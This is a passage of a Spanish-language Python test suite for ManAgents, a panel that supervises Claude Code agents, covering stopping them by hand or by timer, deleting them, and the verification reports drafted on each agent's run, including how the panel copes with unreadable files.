            "«Tercera, para el agente»\nHa tardado 7 min. Su informe está listo para revisar.",
            ("proyecto", "Demo"),
        )
        escritorio.reset_mock()
        self.hay(self.sesion())
        self.panel.vigia_de_agentes.primera_vuelta()
        self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.hay(self.sesion(state="stopped"))
        self.panel.vigia_de_agentes.paso()
        escritorio.mostrar.assert_not_called()

    def test_si_no_se_pudo_parar_se_le_sigue(self):
        self.panel.vigia_de_agentes.primera_vuelta()
        self.maquina.responder(["claude", "stop"], servicios.Resultado(1, "", "no se deja"))
        estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertEqual(estado, 500)
        self.assertEqual(self.panel.vigia_de_agentes.olvidar(self.CORTO), ("Demo", "trabajando"))

    def test_si_no_se_pudo_parar_antes_de_saber_de_el_se_le_sigue_igual(self):
        self.maquina.responder(["claude", "stop"], servicios.Resultado(1, "", "no se deja"))
        self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.panel.vigia_de_agentes.primera_vuelta()
        self.assertEqual(self.panel.vigia_de_agentes.olvidar(self.CORTO), ("Demo", "trabajando"))

    def test_parar_desde_el_panel_queda_apuntado(self):
        self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertIn("parado_a_mano", self.apunte())

    def test_quien_mira_mientras_se_para_ya_ve_que_lo_pararon_desde_el_panel(self):
        self.acabado(*self.PRUEBAS, estado="working")
        de_verdad = self.panel.herramienta.parar_agente

        def y_otra_consulta(*argumentos):  # ya está parado y aún no se ha contestado a quien lo pidió
            de_verdad(*argumentos)
            parada = self.sesion(sessionId=OTRO_ID, state="stopped")
            del parada["pid"]
            self.hay(parada)
            self.pedir("GET", "/api/agentes?nombre=Demo")
            self.assertTrue(self.borrador().is_file())

        with mock.patch.object(self.panel.herramienta, "parar_agente", y_otra_consulta):
            self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 200)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertIn("**Cómo acabó:** No terminó su turno: la pararon desde el panel.", self.borrador().read_text(encoding="utf-8"))

    def test_si_se_para_para_borrarlo_y_no_se_puede_borrar_consta_quien_lo_paro(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        viva = self.sesion(sessionId=OTRO_ID, state="done", status="idle")
        self.hay(viva)
        self.maquina.responder(["claude", "rm"], servicios.Resultado(1, "", "su rama tiene commits"))
        estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})
        self.assertEqual((estado, len(self.maquina.lanzadas(["claude", "stop"]))), (409, 1))
        parada = {**viva, "state": "stopped"}
        del parada["pid"], parada["status"]
        self.hay(parada)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertIn(
            "**Cómo acabó:** Terminó su turno solo; después, la sesión, ya sin trabajar, la pararon desde el panel.",
            self.borrador().read_text(encoding="utf-8"),
        )

    def test_si_no_se_pudo_parar_no_queda_apuntado_que_se_paro(self):
        self.lanzar()
        for antes in (None, "2026-12-20T10:00:00+01:00"):  # la segunda, de una parada anterior: se queda
            informe.anotar_parada(self.configuracion.datos, self.CORTO, antes)
            for fallo in (servicios.Resultado(1, "", "no se deja"), RuntimeError("otra cosa")):
                with self.subTest(antes=antes, fallo=fallo), mock.patch("sys.stderr", io.StringIO()):
                    self.panel.vigia_de_agentes.seguir("Demo", self.CORTO)
                    self.maquina.responder(["claude", "stop"], fallo)
                    estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
                    self.assertEqual((estado, self.apunte()["parado_a_mano"]), (500, antes))
                    self.assertTrue(self.apunte()["informe"])
                    self.assertEqual(self.panel.vigia_de_agentes.olvidar(self.CORTO), ("Demo", "trabajando"))

    def tras_la_orden(self, *veces, orden=("claude", "stop"), respuesta=servicios.Resultado(None, "", "")):
        """La orden da esa `respuesta` (por defecto, se corta) y desde ahí la lista contesta `veces`: sus sesiones, o un `Resultado`."""
        listas = [v if isinstance(v, servicios.Resultado) else servicios.Resultado(0, json.dumps(v), "") for v in veces]
        self.maquina.responder(orden, respuesta)

        def ejecutar(una, **mas):
            if tuple(una[:2]) == orden:
                self.maquina.responder(["claude", "agents"], listas)
            return self.maquina.ejecutar(una, **mas)

        self.panel.herramienta.encargado.ejecutar = ejecutar

    def parada(self, **cambios):
        sesion = self.sesion(sessionId=OTRO_ID, state="stopped", **cambios)
        del sesion["pid"], sesion["status"]
        return sesion

    def mientras_se_le_sigue(self, accion):
        """(código, datos, cuántos avisos llegan después) de pedir esa acción."""
        escritorio = mock.Mock(disponible=True)
        self.panel.avisos = avisos.Avisos(self.configuracion.datos, escritorio, hilo=False)
        self.panel.vigia_de_agentes.primera_vuelta()
        with mock.patch("sys.stderr", io.StringIO()):
            estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": accion, "id": self.CORTO})
        self.panel.vigia_de_agentes.paso()
        return estado, datos, escritorio.mostrar.call_count

    def test_si_la_orden_de_parar_falla_pero_se_para_consta_que_lo_pararon_y_no_se_avisa(self):
        for respuesta in (servicios.Resultado(None, "", ""), servicios.Resultado(1, "", "no se sabe"), RuntimeError("otra cosa")):
            with self.subTest(respuesta):
                self.acabado(*self.PRUEBAS, estado="working")
                informe.anotar_parada(self.configuracion.datos, self.CORTO, None)
                self.tras_la_orden([self.parada()], respuesta=respuesta)
                estado, datos, avisados = self.mientras_se_le_sigue("parar")
                self.assertEqual((estado, avisados), (200, 0))
                self.assertEqual([agente["estado"] for agente in datos["agentes"]], ["parado"])
                self.assertIn("No terminó su turno: la pararon desde el panel.", self.borrador().read_text(encoding="utf-8"))
                self.borrador().unlink()
                self.panel._informes.clear()

    def test_si_la_parada_llega_poco_despues_del_corte_tambien(self):
        self.acabado(*self.PRUEBAS, estado="working")
        viva = self.sesion(sessionId=OTRO_ID)
        self.tras_la_orden([viva], servicios.Resultado(None, "", ""), [viva], [self.parada()])
        with mock.patch.object(servidor, "ESPERA_DE_PARADA", 60):
            estado, _, avisados = self.mientras_se_le_sigue("parar")
        self.assertEqual((estado, avisados, bool(self.apunte()["parado_a_mano"])), (200, 0, True))

    def test_si_no_se_puede_saber_si_se_paro_se_dice_y_se_le_sigue(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.tras_la_orden(servicios.Resultado(None, "", ""), [self.parada()])
        estado, datos, avisados = self.mientras_se_le_sigue("parar")
        self.assertEqual((estado, avisados), (500, 1))  # el aviso es lo que saca de dudas
        self.assertIn("No se sabe si el agente se ha parado", datos["error"])
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertIn("No terminó su turno: la pararon desde el panel.", self.borrador().read_text(encoding="utf-8"))

    def test_si_tras_la_orden_ya_no_sale_en_la_lista_no_se_dice_que_sigue(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.tras_la_orden([])
        estado, datos, _ = self.mientras_se_le_sigue("parar")
        self.assertEqual(estado, 500)
        self.assertIn("No se sabe si el agente se ha parado", datos["error"])
        self.assertIsNotNone(self.apunte()["parado_a_mano"])

    def test_uno_que_ya_estaba_parado_no_pasa_a_parado_a_mano_porque_falle_la_orden(self):
        self.hay(self.parada())
        self.maquina.responder(["claude", "stop"], servicios.Resultado(1, "", "ya estaba parada"))
        estado, _, _ = self.mientras_se_le_sigue("parar")
        self.assertEqual((estado, self.apunte()["parado_a_mano"]), (500, None))

    def test_al_borrar_uno_abierto_se_sigue_si_se_paro_aunque_la_orden_se_corte(self):
        self.hay(self.sesion(state="done", status="idle"))
        self.tras_la_orden([self.parada()])
        estado, _, _ = self.mientras_se_le_sigue("borrar")
        self.assertEqual((estado, len(self.maquina.lanzadas(["claude", "rm"]))), (200, 1))

    def test_al_borrar_uno_abierto_que_no_se_para_no_se_borra(self):
        self.hay(self.sesion(state="done", status="idle"))
        self.maquina.responder(["claude", "stop"], servicios.Resultado(None, "", ""))
        estado, datos, _ = self.mientras_se_le_sigue("borrar")
        self.assertEqual((estado, self.maquina.lanzadas(["claude", "rm"]), self.apunte()["parado_a_mano"]), (409, [], None))
        self.assertIn("no ha contestado a tiempo", datos["error"])

    def test_si_borrar_lo_para_y_no_lo_quita_consta_quien_lo_paro(self):
        """El que espera una respuesta sin proceso: `agentes.borrar` puede tener que pararlo para quitarlo."""
        for despues, a_mano in (([self.parada()], True), (servicios.Resultado(None, "", ""), True), ([self.sesion(state="blocked")], False)):
            with self.subTest(despues):
                self.acabado(*self.PRUEBAS, self.FIN, estado="blocked")
                informe.anotar_parada(self.configuracion.datos, self.CORTO, None)
                self.tras_la_orden(despues, orden=("claude", "rm"), respuesta=servicios.Resultado(1, "", "su rama tiene commits"))
                estado, _, _ = self.mientras_se_le_sigue("borrar")
                self.assertEqual((estado, bool(self.apunte()["parado_a_mano"])), (409, a_mano))

    def test_si_la_parada_no_se_puede_apuntar_se_dice_y_el_agente_queda_parado(self):
        with mock.patch.object(informe, "anotar_parada", side_effect=OSError("disco lleno")), mock.patch("sys.stderr", io.StringIO()) as dicho:
            estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertEqual(estado, 200)
        self.assertIn("agentes", datos)
        self.assertEqual(len(self.maquina.lanzadas(["claude", "stop"])), 1)
        self.assertIn("disco lleno", dicho.getvalue())
        self.assertNotIn("Traceback", dicho.getvalue())

    # ---- Por qué paró: cuenta el último final ----

    def despierta_al_adjuntar(self):
        self.assertEqual(self.adjuntar()[0], 200)
        self.hay(self.sesion(sessionId=OTRO_ID))

    def salta_el_tope(self, como_esta, codigo=0):
        """Ejecuta de verdad lo que ejecutaría el último temporizador, con un `claude` que da así la sesión y sale con ese código al pararla."""
        orden = self.maquina.lanzadas(["systemd-run"])[-1]["orden"]
        orden, entorno = al_saltar(orden)
        with tempfile.TemporaryDirectory() as carpeta:
            claude, paradas = Path(carpeta) / "claude", Path(carpeta) / "paradas"
            (Path(carpeta) / "lista").write_text(json.dumps(como_esta) if isinstance(como_esta, list) else como_esta, encoding="utf-8")
            claude.write_text(
                f'#!/bin/sh\ncd "{carpeta}"\n[ "$1" = agents ] && exec cat lista\necho "$@" >> paradas\nexit {codigo}\n', encoding="utf-8")
            claude.chmod(0o755)
            systemctl = claude.with_name("systemctl")  # el provisional le pregunta si ya tiene el suyo: no
            systemctl.write_text("#!/bin/sh\nexit 3\n", encoding="utf-8")
            systemctl.chmod(0o755)
            subprocess.run(orden, env={**os.environ, **entorno, "PATH": f"{carpeta}:{os.environ['PATH']}"}, timeout=20, check=False)
            return paradas.read_text(encoding="utf-8").splitlines()

    def como_acabo(self):
        self.listar()
        (linea,) = [linea for linea in self.borrador().read_text(encoding="utf-8").splitlines() if "**Cómo acabó:**" in linea]
        return linea.partition("**Cómo acabó:** ")[2]

    def duro(self, minutos):
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({"type": "cost-state", "totalDuration": minutos * 60_000}) + "\n")

    A_MANO = "No terminó su turno: la pararon desde el panel."
    POR_EL_TOPE = "No terminó su turno: la paró el tope de 30 min."
    SOLO = "No terminó su turno: se paró sin que nadie la parara desde el panel ni llegara el tope."

    def parar_a_mano(self):
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 200)
        self.hay(self.parada())

    def test_despertar_al_que_se_paro_a_mano_olvida_que_se_paro_a_mano(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        self.assertEqual(self.como_acabo(), self.A_MANO)
        self.despierta_al_adjuntar()
        self.hay(self.parada())  # y se corta sin haber escrito nada más
        self.assertEqual(self.como_acabo(), self.SOLO)

    def test_si_se_vuelve_a_parar_a_mano_despues_de_despertarlo_consta(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        self.despierta_al_adjuntar()
        self.parar_a_mano()
        self.assertEqual(self.como_acabo(), self.A_MANO)

    def test_si_no_se_llega_a_abrir_sigue_constando_quien_lo_paro(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        with mock.patch.object(self.abiertas, "abrir", side_effect=OSError(24, "Too many open files")):
            self.assertEqual(self.adjuntar()[0], 500)
        self.assertEqual(self.como_acabo(), self.A_MANO)

    def test_adjuntarse_a_uno_en_marcha_no_borra_que_se_ha_pedido_pararlo(self):
        self.acabado(*self.PRUEBAS, estado="working")
        informe.anotar_parada(self.configuracion.datos, self.CORTO, "2026-12-20T10:02:00+01:00")
        self.assertEqual(self.adjuntar()[0], 200)
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.A_MANO)

    def test_el_que_se_corta_pasado_su_primer_tope_no_consta_como_parado_por_el(self):
        """Adjuntarse le da otro tope entero: que lleve más de 30 min no dice que lo parara el tope."""
        self.acabado(*self.PRUEBAS, estado="working")
        self.duro(50)
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.SOLO)
        # El temporizador salta después, con el agente ya parado.
        self.assertEqual(self.salta_el_tope([self.parada()]), [f"stop {self.CORTO}"])
        self.panel._informes.clear()  # como tras reiniciar ManAgents
        self.assertEqual(self.como_acabo(), self.SOLO)

    def test_el_que_para_el_tope_consta_aunque_no_se_sepa_cuanto_duro(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.assertEqual(self.salta_el_tope([self.sesion(sessionId=OTRO_ID)]), [f"stop {self.CORTO}"])
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.POR_EL_TOPE)

    def test_el_que_falla_consta_asi_aunque_despues_salte_el_tope_o_se_pulse_parar(self):
        """Claude Code lo da por «failed», con proceso si fue la API la que rechazó su turno, y ni pararlo lo cambia."""
        self.acabado(*self.PRUEBAS, estado="working")
        self.duro(30)
        fallida = {**self.parada(), "state": "failed"}
        en_pie = {**fallida, "pid": 20831, "status": "idle"}
        for que, hacer in {
            "sin más": lambda: None,
            "salta el tope": lambda: self.salta_el_tope([en_pie]),
            "se pulsa «Parar»": lambda: self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO}),
        }.items():
            for esta in (en_pie, fallida):
                with self.subTest(que, vivo="pid" in esta):
                    self.hay(esta)
                    hacer()
                    (agente,) = self.listar()
                    self.assertEqual((agente["estado"], agente["paro"], agente["vivo"]), ("parado", "fallo", "pid" in esta))
                    self.assertEqual(self.como_acabo(), "No terminó su turno: se paró sola por un fallo.")

    def test_del_que_falla_se_avisa_y_se_deja_de_seguir(self):
        self.lanzar()
        escritorio = mock.Mock(disponible=True)
        self.panel.avisos = avisos.Avisos(self.configuracion.datos, escritorio, hilo=False)
        self.hay(self.sesion(state="failed", status="idle"))
        for _ in range(2):
            self.panel.vigia_de_agentes.paso()
        escritorio.mostrar.assert_called_once()
        self.assertIn("Demo · Agente parado sin acabar", escritorio.mostrar.call_args.args)
        self.assertIsNone(self.panel.vigia_de_agentes.pausa())

    def test_el_que_para_el_provisional_tambien_consta_como_parado_por_el_tope(self):
        """ManAgents se cerró sin llegar a ponerle el suyo."""
        self.hay()
        with mock.patch.object(self.panel.herramienta.encargado, "_crear_tope", side_effect=self.SeCae), self.assertRaises(self.SeCae):
            self.panel.lanzar_agente("Demo", self.linea, self.AUTO)
        self.assertEqual(self.salta_el_tope([self.sesion()]), [f"stop {self.CORTO}"])
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.POR_EL_TOPE)

    def test_el_tope_que_salta_tras_despertarlo_manda_sobre_la_parada_a_mano_de_antes(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        self.assertEqual(self.como_acabo(), self.A_MANO)
        self.despierta_al_adjuntar()
        self.salta_el_tope([self.sesion(sessionId=OTRO_ID)])
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.POR_EL_TOPE)  # sin que haya cambiado su transcripción

    def test_el_tope_de_antes_de_despertarlo_ya_no_cuenta(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.salta_el_tope([self.sesion(sessionId=OTRO_ID)])
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.POR_EL_TOPE)
        self.despierta_al_adjuntar()
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.SOLO)

    def test_si_el_tope_no_pudo_saber_como_estaba_o_no_lo_paro_no_se_inventa(self):
        self.acabado(*self.PRUEBAS, estado="working")
        for como_esta, codigo in (("no es json", 0), ([self.sesion()], 1)):
            with self.subTest(codigo=codigo):
                self.assertIn(f"stop {self.CORTO}", self.salta_el_tope(como_esta, codigo))  # pararlo, siempre
                self.hay(self.parada())
                self.assertEqual(self.como_acabo(), self.SOLO)

    def test_uno_de_antes_de_que_el_tope_dejara_su_marca_se_sigue_deduciendo_de_lo_que_duro(self):
        self.acabado(*self.PRUEBAS, estado="working")
        for marca in (self.configuracion.datos / "agentes").glob("*.tope"):
            marca.unlink()
        self.duro(30)
        self.hay(self.parada())
        self.assertEqual(self.como_acabo(), self.POR_EL_TOPE)

    def paro(self):
        (agente,) = self.listar()
        self.assertEqual(agente["estado"], "parado")
        return agente["paro"]

    def test_la_lista_dice_por_que_paro_y_cambia_si_se_le_despierta_y_vuelve_a_pararse(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.assertNotIn("paro", self.listar()[0])
        self.parar_a_mano()
        self.assertEqual(self.paro(), "panel")
        self.despierta_al_adjuntar()
        self.assertNotIn("paro", self.listar()[0])
        self.salta_el_tope([self.sesion(sessionId=OTRO_ID)])
        self.hay(self.parada())
        self.assertEqual(self.paro(), "tope")
        for abierta in self.abiertas.lista():  # al pararlo acaba la suya
            self.panel.cerrar_terminal(abierta["id"])
        self.despierta_al_adjuntar()
        self.hay(self.parada())
        self.assertEqual(self.paro(), "nadie")

    def test_la_lista_lo_dice_tambien_del_que_ya_esta_conservado(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        self.assertEqual(self.conservar()[0], 200)
        self.assertEqual((self.paro(), self.listar()[0]["conservado"]), ("panel", True))

    def test_si_falla_al_averiguarlo_no_consta_y_la_lista_sale_igual(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.parar_a_mano()
        with mock.patch.object(self.panel.herramienta, "como_se_paro", side_effect=RuntimeError("roto")):
            self.assertEqual(self.paro(), "no consta")
        self.assertEqual(self.paro(), "panel")
        for marca in (self.configuracion.datos / "agentes").glob("*.tope"):
            marca.unlink()
        informe.apuntar(self.configuracion.datos, self.CORTO, {"tope": "treinta", "parado_a_mano": None})
        self.duro(30)
        self.assertEqual(self.paro(), "no consta")

    def test_de_una_sesion_de_la_persona_no_se_deduce_el_tope_que_no_lleva(self):
        self.acabado(*self.PRUEBAS, estado="working")
        (self.configuracion.datos / "agentes" / f"{self.CORTO}.json").unlink()
        for marca in (self.configuracion.datos / "agentes").glob("*.tope"):
            marca.unlink()
        self.duro(50)
        self.hay(self.parada(name="Errores backend"))
        self.assertEqual((self.listar()[0]["auto"], self.paro()), (False, "nadie"))
        self.hay(self.sesion(sessionId=OTRO_ID, name="Errores backend"))
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 200)
        self.hay(self.parada(name="Errores backend"))
        self.assertEqual(self.paro(), "panel")

    def test_al_borrarlo_se_va_la_marca_de_su_tope(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 200)
        self.assertEqual(list((self.configuracion.datos / "agentes").glob("*.tope")), [])

    def test_un_agente_que_acaba_deja_un_borrador_fuera_de_la_boveda_con_sus_afirmaciones_cotejadas(self):
        self.lanzar()
        escribe = [
            {"type": "assistant", "timestamp": "2026-12-20T10:01:30.000Z", "message": {"content": [
                {"type": "tool_use", "id": "w1", "name": "Write", "input": {"file_path": self.apunte()["afirmaciones"]}}]}},
            {"type": "user", "timestamp": "2026-12-20T10:01:31.000Z", "message": {"content": [
                {"type": "tool_result", "tool_use_id": "w1", "content": "File created", "is_error": False}]}},
        ]
        self.configuracion.datos.joinpath("agentes", f"{self.CORTO}.json").unlink()  # que `acabado` lo vuelva a apuntar
        self.acabado(*self.PRUEBAS, *escribe, self.FIN, afirmaciones=self.DICE)
        self.assertEqual(self.pedir("GET", "/api/agentes?nombre=Demo")[0], 200)
        guardado = self.borrador().read_text(encoding="utf-8")
        self.assertIn("**Cómo acabó:** Terminó su turno solo.", guardado)
        self.assertIn("- **1.** ✓ Pasan las pruebas", guardado)
        self.assertIn("- **2.** — Va más rápido", guardado)
        self.assertIn("Ran 4 tests", guardado)
        # Escribir sus afirmaciones donde se le pidió no es escribir fuera de sitio.
        self.assertIn("Escribió fuera de su worktree y de la bóveda (de lo que apuntó la herramienta): no.", guardado)
        self.assertEqual(self.en_la_boveda(), [])

        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(estado, 200)
        self.assertEqual((datos["estado"], datos["guardado"]), ("borrador", None))
        self.assertTrue(datos["informe"].startswith("# Informe del agente · Tercera, para el agente"))

    # ---- Con su apunte o sus afirmaciones sin leer ----

    INFORME = f"/api/informe?nombre=Demo&id={CORTO}"

    def ilegible(self, ruta):
        """Que no se pueda leer, también si las pruebas las pasa root; devuelve cómo volver a dejarlo."""
        ruta, aparte = Path(ruta), Path(f"{ruta}.aparte")
        ruta.rename(aparte)
        ruta.mkdir()

        def de_vuelta():
            ruta.rmdir()
            aparte.rename(ruta)

        return de_vuelta

    def ruta_del_apunte(self):
        return self.configuracion.datos / "agentes" / f"{self.CORTO}.json"

    def entradas_del_agente(self):
        return [entrada.titulo for entrada in self.bitacora()].count("2026-12-20 · Agente · Tercera, para el agente")

    def listar(self):
        estado, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(estado, 200, datos)
        return datos["agentes"]

    def test_si_su_apunte_falla_al_hacer_el_borrador_se_dice_y_al_poder_leerlo_se_completa(self):
        self.acabado(*self.PRUEBAS, estado="stopped", afirmaciones=self.CUENTA)
        informe.anotar_parada(self.configuracion.datos, self.CORTO, "2026-12-20T10:02:00+01:00")
        de_vuelta = self.ilegible(self.ruta_del_apunte())
        self.listar()
        a_medias = self.pedir("GET", self.INFORME)[1]["informe"]
        self.assertIn("⚠ No se pudo leer lo que ManAgents apuntó de este agente", a_medias)
        self.assertIn(str(self.ruta_del_apunte()), a_medias)
        self.assertIn("no consta si la pararon desde el panel o la paró el tope", a_medias)
        self.assertNotIn("antes de que ManAgents pidiera", a_medias)
        self.assertEqual(self.entradas_del_agente(), 0)
        de_vuelta()
        self.listar()  # sin que nada cambie en su sesión
        entero = self.borrador().read_text(encoding="utf-8")
        self.assertIn("- **1.** ✓ Pasan las pruebas", entero)
        self.assertIn("la pararon desde el panel", entero)
        self.assertNotIn("No se pudo leer", entero)
        self.assertEqual(self.entradas_del_agente(), 1)
        self.listar()
        self.assertEqual(self.entradas_del_agente(), 1)

    def test_si_fallan_sus_afirmaciones_se_dice_y_al_poder_leerlas_se_completa(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        de_vuelta = self.ilegible(self.apunte()["afirmaciones"])
        self.listar()
        a_medias = self.borrador().read_text(encoding="utf-8")
        self.assertIn(self.apunte()["afirmaciones"], a_medias)
        self.assertIn("⚠ Faltan sus afirmaciones", a_medias)
        de_vuelta()
        self.listar()
        self.assertIn("- **1.** ✓ Pasan las pruebas", self.borrador().read_text(encoding="utf-8"))
        self.assertEqual(self.entradas_del_agente(), 1)

    def test_si_solo_falla_la_lectura_de_sus_afirmaciones_tambien_se_completa(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        with mock.patch.object(informe, "leer_afirmaciones", side_effect=boveda.NotaIlegible("se atascó")):
            self.listar()
        self.assertIn("⚠ Faltan sus afirmaciones y lo que dejó para la bitácora. se atascó", self.borrador().read_text(encoding="utf-8"))
        self.listar()
        self.assertIn("- **1.** ✓ Pasan las pruebas", self.borrador().read_text(encoding="utf-8"))

    def test_si_solo_falla_la_lectura_de_su_entrada_no_se_pierde(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        with mock.patch.object(informe, "leer_entrada", side_effect=boveda.NotaIlegible("se atascó")):
            self.listar()
        a_medias = self.borrador().read_text(encoding="utf-8")
        self.assertIn("- **1.** ✓ Pasan las pruebas", a_medias)
        self.assertIn("⚠ Su entrada en la bitácora no se pudo apuntar. se atascó", a_medias)
        self.listar()
        self.assertEqual(self.entradas_del_agente(), 1)
        self.assertNotIn("no se pudo apuntar", self.borrador().read_text(encoding="utf-8"))

    def test_con_la_bitacora_ilegible_hay_informe_lo_dice_y_al_poder_leerla_se_completa(self):
        ruta = self.notas / "Bitacora.md"
        for afirmaciones, entradas in ((self.DICE, 0), (self.CUENTA, 1)):  # la segunda deja algo para la bitácora
            with self.subTest(entradas=entradas):
                self.hay()  # que no se haga ya un borrador al lanzarlo
                self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=afirmaciones)
                antes, de_vuelta = ruta.read_bytes(), self.ilegible(ruta)
                self.listar()
                estado, datos = self.pedir("GET", self.INFORME)
                self.assertEqual(estado, 200, datos)
                self.assertIn(f"Bitácora: no se sabe si tiene una entrada que apunte a este informe. No se puede leer {ruta}", datos["informe"])
                self.assertNotIn("ninguna entrada apunta", datos["informe"])
                self.assertIn("✓ Pasan las pruebas", datos["informe"])
                self.assertEqual(self.conservar()[0], 409)
                self.assertEqual(list(ruta.iterdir()), [])
                de_vuelta()
                self.assertEqual(ruta.read_bytes(), antes)
                self.listar()
                self.assertNotIn("no se sabe si tiene", self.borrador().read_text(encoding="utf-8"))
                self.assertEqual(self.entradas_del_agente(), entradas)
                self.assertIn("Sesión de ayer", ruta.read_text(encoding="utf-8"))
                self.borrador().unlink()
                self.ruta_del_apunte().unlink()
                self.panel._informes.clear()

    @unittest.skipIf(os.geteuid() == 0, "root lee también lo que no tiene permiso")
    def test_con_la_bitacora_sin_permiso_de_lectura_hay_informe_y_no_se_reescribe(self):
        ruta = self.notas / "Bitacora.md"
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        antes = ruta.read_bytes()
        ruta.chmod(0)
        estado, datos = self.pedir("GET", self.INFORME)
        ruta.chmod(0o644)
        self.assertEqual((estado, ruta.read_bytes()), (200, antes))
        self.assertIn("Bitácora: no se sabe si tiene una entrada", datos["informe"])

    def test_con_las_tareas_ilegibles_hay_informe_lo_dice_y_al_poder_leerlas_se_completa(self):
        ruta = self.notas / "Tareas.md"
        self.hay()  # que no se haga ya un borrador al lanzarlo
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        antes, de_vuelta = ruta.read_bytes(), self.ilegible(ruta)
        self.listar()
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual((estado, datos.get("estado")), (200, "borrador"), datos)
        self.assertIn(f"Tarea: no se sabe cómo está. No se puede leer {ruta}", datos["informe"])
        self.assertNotIn("ya no está en Tareas.md", datos["informe"])
        self.assertIn("✓ Pasan las pruebas", datos["informe"])
        self.assertEqual(self.entradas_del_agente(), 1)
        estado, datos = self.conservar()
        self.assertEqual((estado, self.en_la_boveda()), (409, []))
        self.assertIn("no se puede leer", datos["error"])
        self.assertEqual(list(ruta.iterdir()), [])
        de_vuelta()
        self.assertEqual(ruta.read_bytes(), antes)
        self.listar()
        entero = self.borrador().read_text(encoding="utf-8")
        self.assertIn("  - Tarea: sigue con `#auto`.", entero)
        self.assertNotIn("falta:", entero)
        self.assertEqual(self.entradas_del_agente(), 1)
        self.assertEqual(self.conservar()[0], 200)

    def test_con_las_tareas_ilegibles_se_ve_el_informe_de_uno_que_trabaja(self):
        self.acabado(*self.PRUEBAS, estado="working")
        self.ilegible(self.notas / "Tareas.md")
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual((estado, datos.get("estado")), (200, "trabajando"), datos)
        self.assertIn("Tarea: no se sabe cómo está.", datos["informe"])

    @unittest.skipIf(os.geteuid() == 0, "root lee también lo que no tiene permiso")
    def test_con_las_tareas_sin_permiso_de_lectura_hay_informe_y_no_se_reescriben(self):
        ruta = self.notas / "Tareas.md"
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        antes = ruta.read_bytes()
        ruta.chmod(0)
        estado, datos = self.pedir("GET", self.INFORME)
        ruta.chmod(0o644)
        self.assertEqual((estado, ruta.read_bytes()), (200, antes), datos)
        self.assertIn("Tarea: no se sabe cómo está.", datos["informe"])

    def test_con_su_borrador_ilegible_se_vuelve_a_componer_sin_pisarlo(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.listar()
        de_vuelta = self.ilegible(self.borrador())
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual((estado, datos.get("estado")), (200, "borrador"), datos)
        self.assertIn("✓ Pasan las pruebas", datos["informe"])
        self.assertEqual(list(self.borrador().iterdir()), [])
        self.transcripcion.unlink()  # sin su sesión ya no hay de dónde: se dice qué fichero es
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual(estado, 500)
        self.assertTrue(datos["error"].startswith(f"No se puede leer {self.borrador()}"), datos)
        de_vuelta()
        self.assertIn("✓ Pasan las pruebas", self.pedir("GET", self.INFORME)[1]["informe"])

    def test_con_su_informe_conservado_ilegible_salen_los_agentes_y_las_tareas_y_no_se_pisa(self):
